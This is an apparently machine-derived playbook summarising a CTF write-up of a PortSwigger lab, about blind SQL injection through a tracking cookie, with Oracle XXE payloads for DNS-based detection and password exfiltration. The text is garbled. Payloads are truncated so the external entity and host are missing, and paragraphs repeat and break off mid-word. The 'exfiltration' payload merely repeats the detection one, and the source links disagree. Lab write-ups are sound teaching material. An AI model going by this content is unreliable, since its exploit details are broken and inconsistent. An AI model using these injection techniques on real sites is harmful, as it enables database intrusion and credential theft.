# Blind SQL injection with out-of-band interaction

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-E47551B91EFA8069`
> Repository: siunam321/CTF-Writeups
> Original path: Portswigger-Labs/SQL-Injection/SQLi-16/README.md
> Source: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/Portswigger-Labs/SQL-Injection/SQLi-16/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `sql_injection`
**Platform:** Unknown
**Difficulty:** 

## Description

Welcome to my another writeup! In this Portswigger Labs lab, you'll learn: Blind SQL injection with out-of-band data exfiltration! Without further ado, let's dive in. Overall difficulty for me (From 1-10 stars): ★★☆☆☆☆☆☆☆☆

## Concept

Welcome to my another writeup! In this Portswigger Labs lab, you'll learn: Blind SQL injection with out-of-band data exfiltration! Without further ado, let's dive in. Overall difficulty for me (From 1-10 stars): ★★☆☆☆☆☆☆☆☆

## Objective

Reproduce the documented solution for Blind SQL injection with out-of-band data exfiltration and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Exploitation
- Blind SQL injection with DNS lookup
- Blind SQL injection with DNS lookup (command 2)
- Blind SQL injection with DNS lookup (command 3)
- Dectecting blind SQL injection with DNS lookup
- Dectecting blind SQL injection with DNS lookup (command 2)
- Dectecting blind SQL injection with DNS lookup (command 3)

## Tools

burpsuite

## Phases

### exploitation: Exploitation

Home page: Cookies: When we go to /, it'll set a new cookie called TrackingId. This looks like a tracking cookie for analytics. The SQL query may looks like this: That being said, we can try to perform SQL injection. To do so, I'll try to trigger an SQL query error: However, it seems like we don't recieve any response when we modified the tracking cookie. Maybe carries out the SQL query asynchronously? The application continues processing the user's request in the original thread, and uses anoth

Documented artifact:
SELECT TrackingId FROM tracking WHERE TrackingId = ''

**Expected:** returns any data, or on whether a database error occurs, or on the time taken to execute the query.

### exploitation: Blind SQL injection with DNS lookup

In the PortSwigger's SQL injection cheat sheet, there's a DNS lookup payloads: Since we don't know which DBMS (Database Management System) is using, we need to try them all one by one. First, go to Burp Suite's Collaborator and click "Copy to clipboard": Then, we'll try Oracle XXE vulnerability to trigger a DNS lookup: Payload: The SQL query may become: Let's send the payload! Note: The payload needs to be URL encoded. Burp Suite's Collaborator: We've recieved 4 DNS lookups! Which means the Trac

Documented artifact:
SELECT EXTRACTVALUE(xmltype(' %remote;]>'),'/l') FROM dual

### exploitation: Blind SQL injection with DNS lookup (command 2)

In the PortSwigger's SQL injection cheat sheet, there's a DNS lookup payloads: Since we don't know which DBMS (Database Management System) is using, we need to try them all one by one. First, go to Burp Suite's Collaborator and click "Copy to clipboard": Then, we'll try Oracle XXE vulnerability to trigger a DNS lookup: Payload: The SQL query may become: Let's send the payload! Note: The payload needs to be URL encoded. Burp Suite's Collaborator: We've recieved 4 DNS lookups! Which means the Trac

Documented artifact:
1G73QrMQUaCdamOl' UNION SELECT EXTRACTVALUE(xmltype(' %remote;]>'),'/l') FROM dual--

### exploitation: Blind SQL injection with DNS lookup (command 3)

In the PortSwigger's SQL injection cheat sheet, there's a DNS lookup payloads: Since we don't know which DBMS (Database Management System) is using, we need to try them all one by one. First, go to Burp Suite's Collaborator and click "Copy to clipboard": Then, we'll try Oracle XXE vulnerability to trigger a DNS lookup: Payload: The SQL query may become: Let's send the payload! Note: The payload needs to be URL encoded. Burp Suite's Collaborator: We've recieved 4 DNS lookups! Which means the Trac

Documented artifact:
SELECT TrackingId FROM tracking WHERE TrackingId = '1G73QrMQUaCdamOl' UNION SELECT EXTRACTVALUE(xmltype(' %remote;]>'),'/l') FROM dual--'

### exploitation: Dectecting blind SQL injection with DNS lookup (command 2)

In the PortSwigger's SQL injection cheat sheet, there's a DNS lookup payloads: Since we don't know which DBMS (Database Management System) is using, we need to try them all one by one. First, go to Burp Suite's Collaborator and click "Copy to clipboard": Then, we'll try Oracle XXE vulnerability to trigger a DNS lookup: Payload: The SQL query may become: Let's send the payload! Note: The payload needs to be URL encoded. Burp Suite's Collaborator: We've recieved 4 DNS lookups! Which means the Trac

Documented artifact:
UtpAUCPaD1W1twLc' UNION SELECT EXTRACTVALUE(xmltype(' %remote;]>'),'/l') FROM dual--

### exploitation: Dectecting blind SQL injection with DNS lookup (command 3)

In the PortSwigger's SQL injection cheat sheet, there's a DNS lookup payloads: Since we don't know which DBMS (Database Management System) is using, we need to try them all one by one. First, go to Burp Suite's Collaborator and click "Copy to clipboard": Then, we'll try Oracle XXE vulnerability to trigger a DNS lookup: Payload: The SQL query may become: Let's send the payload! Note: The payload needs to be URL encoded. Burp Suite's Collaborator: We've recieved 4 DNS lookups! Which means the Trac

Documented artifact:
SELECT TrackingId FROM tracking WHERE TrackingId = 'UtpAUCPaD1W1twLc' UNION SELECT EXTRACTVALUE(xmltype(' %remote;]>'),'/l') FROM dual--'

### exploitation: Data exfiltration via blind SQL injection with DNS lookup

Having confirmed a way to trigger out-of-band interactions, you can then use the out-of-band channel to exfiltrate data from the vulnerable application. In the PortSwigger's SQL injection cheat sheet, there's a DNS lookup with data exfiltration payloads: Since we found the DBMS is Oracle, we can use Oracle's payload: Then, in the lab background, there's a table called users, with columns called username and password. To exfiltrate administrator user's password, we can use the following payload:

Documented artifact:
SELECT EXTRACTVALUE(xmltype(' %remote;]>'),'/l') FROM dual

### exploitation: Data exfiltration via blind SQL injection with DNS lookup (command 2)

Having confirmed a way to trigger out-of-band interactions, you can then use the out-of-band channel to exfiltrate data from the vulnerable application. In the PortSwigger's SQL injection cheat sheet, there's a DNS lookup with data exfiltration payloads: Since we found the DBMS is Oracle, we can use Oracle's payload: Then, in the lab background, there's a table called users, with columns called username and password. To exfiltrate administrator user's password, we can use the following payload:

Documented artifact:
UtpAUCPaD1W1twLc' UNION SELECT EXTRACTVALUE(xmltype(' %remote;]>'),'/l') FROM dual--

## Source

- Repository: `siunam321/CTF-Writeups`
- Path: `Portswigger-Labs/SQL-Injection/SQLi-16/README.md`
- Commit: `da3d58ac75cd60100efc9c824c55750688cd238e`
- URL: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/Portswigger-Labs/SQL-Injection/SQLi-16/README.md
- Source: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/Portswigger-Labs/SQL-Injection/SQLi-17/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
